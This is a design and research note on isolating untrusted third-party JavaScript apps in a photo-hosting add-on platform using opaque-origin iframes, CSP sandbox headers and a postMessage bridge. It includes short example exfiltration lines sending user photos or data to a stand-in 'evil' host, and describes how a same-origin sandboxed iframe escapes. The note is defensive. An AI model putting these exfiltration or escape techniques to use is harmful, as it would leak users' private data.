# Research: executing third-party frontend code

## Threat model

An installed app is **arbitrary JavaScript from a GitHub repository**. It may be malicious, or benign
but compromised later (maintainer account takeover, malicious update). We want:

1. It cannot act as the user beyond the permissions it declared and the user accepted.
2. It cannot read ICA's or Immich's credentials, cookies or other apps' data.
3. It cannot touch the container (filesystem, env, network position) at all.
4. Best effort: it cannot ship the user's photos to a third-party server.

## Why "just use an iframe" is not enough

- `<iframe sandbox="allow-scripts allow-same-origin">` served from the **same origin** as the host is
  no sandbox: the frame can reach `parent.document`, remove its own `sandbox` attribute and reload,
  read cookies/localStorage, and call every host API with the user's session.
- A frame without the `sandbox` attribute that is opened **directly in a tab** (user clicks a link,
  or the plugin calls `window.open`) is same-origin with the host. → The sandbox must be enforced by
  the **response header** `Content-Security-Policy: sandbox …`, not only by the iframe attribute.
- Without network restrictions an app can `fetch('https://evil.example', {body: photos})`.

## Chosen mechanism (verified empirically)

Each app document is served with:

```
Content-Security-Policy: sandbox allow-scripts allow-forms;
  default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline';
  img-src 'self' blob: data:; font-src 'self' data:; media-src 'self' blob:;
  connect-src 'none'; form-action 'none'; base-uri 'none'; frame-src 'none'; worker-src 'self' blob:; webrtc 'block'
```

Probe in [`sandbox-probe/`](./sandbox-probe) (headless Chromium, Dec 2026) confirmed:

| Check | Result |
|---|---|
| Document origin | opaque (`postMessage` origin is `"null"`) |
| `localStorage` / `document.cookie` | throw `SecurityError` |
| `parent.document` | blocked |
| `<script type=module src=/p/app.js>` | loads (needs `Access-Control-Allow-Origin: *` on app assets because module scripts are CORS fetches from origin `null`) |
| CSP `'self'` inside the sandboxed doc | still matches the server's origin (scripts/images load) |
| `fetch('/api')` and `fetch('https://example.com')` | blocked by `connect-src 'none'` |
| `<img src="https://example.com/…">` | blocked by `img-src` |
| Same-server `<img>` request | sent **without** the host's `SameSite=Lax` cookie (opaque origin ⇒ cross-site) |
| `MessageChannel` port transfer host ⇄ frame | works |

## Known limitations (documented, not solved)

- **Exfiltration of granted data is not fully preventable.** A frame can navigate *itself*
  (`location = 'https://evil/?d=…'`); CSP `navigate-to` was dropped from the spec. Also DNS-prefetch
  and similar side channels. Mitigations: the host treats any second `load` event of an app frame as
  a navigation, revokes the frame's port and replaces the frame with an error; no `allow-popups`,
  no `allow-top-navigation`. The honest promise is therefore: *an app can only read what you granted
  it; a malicious app might leak that.* The UI must say so.
- **Denial of service / UI spoofing inside the frame** (infinite loops, fake login forms). Mitigation: the
  host draws all trusted UI (dialogs, permission prompts, toasts) **outside** the frame; the frame
  gets a clearly delimited area; CPU hogs are only fixable by closing the app.
- **Frame handshake hijack:** any document loaded in the frame also has origin `null`, so origin checks
  can't distinguish it. The host hands out exactly one port per frame load, bound to that iframe's
  `contentWindow`, and tears the frame down on re-navigation.
- Browser differences: Chromium verified; Firefox/Safari must be covered by the e2e suite.

## Alternatives considered

| Approach | Verdict |
|---|---|
| Separate origin per app (subdomains) | Strongest browser isolation but needs wildcard DNS + TLS — too hard for typical self-hosters. Can be added later as an option because the app ⇄ host protocol is already postMessage. |
| JS realms (SES/Compartments, ShadowRealm, QuickJS-in-WASM like Figma's main thread) | Isolates logic but no DOM; apps would need a UI bridge. Too restrictive for "a normal web app" DX. |
| Web Workers | No DOM. Same problem. |
| Trusting apps, same origin (Home Assistant custom panels, Directus, Nextcloud style) | Simplest, but one bad app owns the whole system. Rejected. |
| Opaque-origin iframe + CSP + RPC bridge (Grafana/VS Code webview/Shopify App Bridge style) | **Chosen.** Real web apps with any framework; host mediates every capability. |
